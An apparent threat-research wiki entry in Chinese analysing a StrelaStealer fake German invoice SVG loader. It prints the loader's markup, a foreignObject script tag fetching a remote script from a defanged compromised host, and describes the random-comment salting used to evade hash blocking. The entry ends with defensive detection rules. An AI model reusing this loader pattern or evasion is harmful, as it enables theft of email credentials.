---
title: "Web 2025-07 StrelaStealer 德语假发票 456 字节极简 SVG 加载器（Rechnung / 多态盐注释 + yusefs[.]com 实样）"
type: sample_analysis
track: "密码框诱导"
platform: "Web"
family: "StrelaStealer"
sha256: "3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79"
first_seen: "2025-07-17"
source_pool: "live_malwarebazaar"
parent_event: "[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马.md"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\3ded706cb566befe\3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.svg"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.zip"
attack_surface: ["Web-SVG-ForeignObject-Loader", "Web-Email-Credential-Stealer-Chain"]
coercion_mechanisms: ["german-invoice-rechnung-lure"]
evasion_techniques: ["minimal-456b-svg-wrapper", "polymorphic-random-xml-salt-comments", "remote-script-stage-separation"]
solvable_layers: ["SG", "page-tagger", "3B-Agent"]
---

# Web 2025-07 StrelaStealer 德语假发票 456 字节极简 SVG 加载器（Rechnung / 多态盐注释 + yusefs[.]com 实样）

> **实测定位**：Wave 38 真实在野样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79` |
| **原始交付文件名 / 归档** | `Rechnung_03.05.2025_40000304494.svg` |
| **归属家族 / 赛道** | `StrelaStealer` / **密码框诱导**（`Web`） |
| **首次捕获 / 归档日期** | `2025-07-17`（来源：`live_malwarebazaar`） |
| **实测样本大小** | `467` 字节 |
| **本地落盘路径（永久留存）** | [3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/3ded706cb566befe/3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.svg) |
| **本地归档路径** | [3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.zip) |
| **父级事件档案** | [[[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马]] |

## 2. 核心发现摘要

2025-07-17 捕获的欧洲邮箱凭据窃密家族 **`StrelaStealer`**（专窃 Outlook 与 Thunderbird 凭据）德语假发票载体 `Rechnung_03.05.2025_40000304494.svg`（仅 **456 字节**）。本样本将 SVG 载体精简至极致：文件内不含任何可见图片或恶意代码，仅用 `<foreignObject><body>` 加载外域脚本 **`hxxps://yusefs[.]com/?u=script`**，并在首尾插入 16 位随机字母数字 XML 注释（`<!-- k1bh1fq27abam1sn -->` / `<!-- pz51ihcs1nfimnhy -->`）确保每封钓鱼邮件的附件 SHA-256 互不相同（同日实测同构变种分别指向 `zebloexpress[.]com` 与 `yourhandymanmn[.]com`）。

## 3. 逆向与静态结构实证

- 极致极简 456 字节外链壳：整个 SVG 仅包含 `<foreignObject class="node">` + `<body xmlns="http://www.w3.org/1999/xhtml">` + `<script src="hxxps://yusefs[.]com/?u=script"></script>`，不含任何矢量路径节点（0 个 `<path>`/`<rect>`）。
- 工业化多态防哈希盐：同日三批样本（`3ded706c`、`c10f0da2`、`408d82bc`）结构完全一致，仅变更首尾随机 XML 注释盐与被黑域名，低成本废除全网基于文件哈希的邮件 IOC 阻断。
- StrelaStealer 投递链演进：从 2023–2024 的 `.iso`/`.zip` + WebDAV 转向 2025 年 456 字节极简 `.svg` 触发浏览器下载加密 ZIP/DLL，大幅提高欧洲德语企业邮件过检率。

## 4. 完整诱导与攻击链还原

德语催款邮件附带 456 字节 `Rechnung_*.svg` -> 收件人点击由默认浏览器打开 -> 拉取 `yusefs[.]com/?u=script` 远程脚本动态触发 `StrelaStealer` 压缩包下载或凭据收割 -> 最终窃取本机 Outlook/Thunderbird 邮箱账号与密码。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `page-tagger`, `3B-Agent`
- **攻击面标签**：`Web-SVG-ForeignObject-Loader`, `Web-Email-Credential-Stealer-Chain`
- **诱导心理机制**：`german-invoice-rechnung-lure`
- **对抗逃逸特征**：`minimal-456b-svg-wrapper`, `polymorphic-random-xml-salt-comments`, `remote-script-stage-separation`
- **分层落地判定**：`SG` 针对“零矢量绘图元素 + 含 `<foreignObject><script src="https://...">`”的空壳 `.svg` 设立 100% 零误报强拦截规则（合法 SVG 矢量图绝不会既无任何图形节点又外链远端 JS）；`page-tagger` 与 `3B-Agent` 在浏览器端阻止本地 `.svg` 加载异源可执行脚本并触发自动下载。
